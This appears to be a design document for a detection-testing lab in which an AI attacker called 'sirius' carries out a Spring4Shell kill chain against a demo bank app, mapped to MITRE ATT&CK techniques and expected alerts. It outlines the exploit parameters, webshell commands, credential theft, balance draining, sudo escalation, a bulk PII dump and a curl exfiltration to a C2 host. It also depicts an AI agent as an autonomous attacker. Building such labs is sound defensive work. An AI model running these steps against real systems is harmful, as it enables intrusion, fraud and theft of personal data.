# Kill Chain — MITRE ATT&CK mapping & detection signals

This is the exact sequence the `sirius` attacker executes (identical in LLM and
`--scripted` modes), the artifact each stage leaves behind, and what a security
stack should observe. The attack is deliberately **loud, not evasive** — the
point is for your detection tooling to catch every stage and correlate them into
one incident.

Actors: 👩 **Susan Sterling** (victim, balance $5,000) · 🤖 **`sirius`** (AI
attacker in the external segment) · 🛡️ **your security stack** (endpoint/runtime + cloud).

| # | Stage | MITRE | What `sirius` does | Artifact / observable signal |
|---|-------|-------|--------------------|------------------------------|
| 0 | Baseline | — | Susan logs in from the web UI (`web` → `api` → `db`) | Normal auth + balance read; `transactions` login row. Establishes the benign baseline. |
| 1 | Recon | T1595 | `GET /api/health`, `GET /api/profile` from the external segment | Unusual inbound HTTP to the API from the attacker pod |
| 2 | Initial Access | **T1190** | Spring4Shell (CVE-2022-22965): POST crafted `class.module.classLoader.resources.context.parent.pipeline.first.*` params to `/api/profile`, reconfiguring Tomcat's AccessLogValve to write `shell.jsp` into `webapps/ROOT/` | **Tomcat process writes a `.jsp` file into the web root** — the signature Spring4Shell artifact; new executable content on a server workload |
| 3 | Execution | **T1059** | `GET /shell.jsp?pwd=j&cmd=id` (webshell → `/bin/sh -c`) | **Tomcat (`java`) spawns `sh`/child processes** — a web server should never fork shells |
| 4 | Credential Access | **T1552.001** | `cat .../WEB-INF/classes/application.properties` to read DB creds | Web process reads a secrets/config file; plaintext DB credentials harvested |
| 5 | Impact | **T1565.001** | `psql UPDATE customers SET balance=0 WHERE username=susan` from the compromised web tier | **DB write from the web tier draining an account**; balance goes $5,000 → $0 (visible live in the UI); new `transactions` row |
| 6 | Privilege Escalation | **T1548.003** | `sudo id` — `tomcat` → root via passwordless sudo (SUID `/usr/local/bin/backup` is an alternate path) | **uid→0 transition** under the Tomcat process tree; unexpected `sudo`/privilege change on a workload |
| 7 | Collection | **T1005** | Root `psql` bulk `SELECT` of the entire `customers` table (names, SSNs, emails, account numbers, balances, plaintext passwords) | **Bulk read of the crown-jewel PII table** by a newly-root process |
| 8 | Exfiltration | **T1041** | `curl` the CSV dump to `http://c2:9000/exfil` (external segment) | **Outbound data transfer from the web tier to an external host** — cross-segment egress of PII |

## Why the exploit actually works here (not simulated)

- **Vulnerable stack by design:** Spring MVC **5.3.17** WAR on **standalone
  Tomcat 9.0.60 / JDK 11** — all preconditions for CVE-2022-22965 (WAR
  deployment, non-embedded Tomcat, JDK 9+, affected Spring < 5.3.18).
- **Bindable POJO surface:** `ProfileController#updateProfile(CustomerForm)`
  binds arbitrary request params onto a bean — the exact data-binding sink the
  CVE abuses.
- **Writable web root:** the image `chown`s `$CATALINA_HOME` to `tomcat`, so the
  valve can write `shell.jsp` into `webapps/ROOT/`. Tomcat's global `*.jsp`
  mapping serves it even though the DispatcherServlet owns `/`.
- **Planted footholds:** the entrypoint runs Tomcat as unprivileged `tomcat`,
  then plants passwordless `sudo` **and** a SUID-root `/usr/local/bin/backup`, so
  the uid→0 jump is a real, observable transition.
- **Discoverable creds:** DB credentials live in `application.properties` inside
  the WAR (T1552.001) and in the process environment — multiple realistic paths.

## The correlated incident

Individually each event is suspicious; together they are unmistakable. A security
stack should link: `.jsp` write → `java` spawns `sh` → secrets file read → DB
write draining an account → uid→0 → bulk PII read → outbound to the external
segment — into **one** incident spanning the `api` workload, the `db`, and the
external `c2`, driven by the `sirius` pod. That single-timeline correlation across
endpoint/runtime and cloud is the value story.
